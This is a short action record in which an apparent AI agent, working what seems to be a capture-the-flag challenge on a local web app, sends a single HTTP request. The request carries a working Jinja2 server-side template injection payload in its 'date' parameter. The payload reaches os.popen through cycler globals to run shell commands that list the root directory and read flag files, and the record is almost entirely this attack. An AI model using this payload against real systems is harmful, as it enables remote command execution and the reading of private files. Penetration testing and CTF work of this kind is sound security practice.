# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"SSTI 利用：通过 cycler.globals.os 执行命令读取根目录与 flag 文件","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":{"Cookie":"session=.eJwlzsENwzAIAMBdePcBAWyTZSIwROk3aV5Vd2-l3gT3hm0_6zpgfZ13PWB7Jqxgzm3hDLedvbm0bL5g16ZUSuQyGYVGkQdbJodE0xTE2XlkTvOi6DhcUsSz4x5qi6AMjSphzc5zjjaRk0ULjaLSp4SHBRH8IvdV539D8PkCt8svlw.aw7Kyg.EOBm2hSee_EbR8y4nCv7Bvpysj8"},"keyword":"Reminder will be sent on","max-body-size":8000,"method":"GET","query":{"date":"{{ cycler.__init__.__globals__.os.popen('ls / ; cat /flag* /home/*/flag* 2\u003e/dev/null').read() }}"},"save-packet":true,"url":"http://127.0.0.1:5003/remind"},"identifier":"ssti_rce_flag"}
```

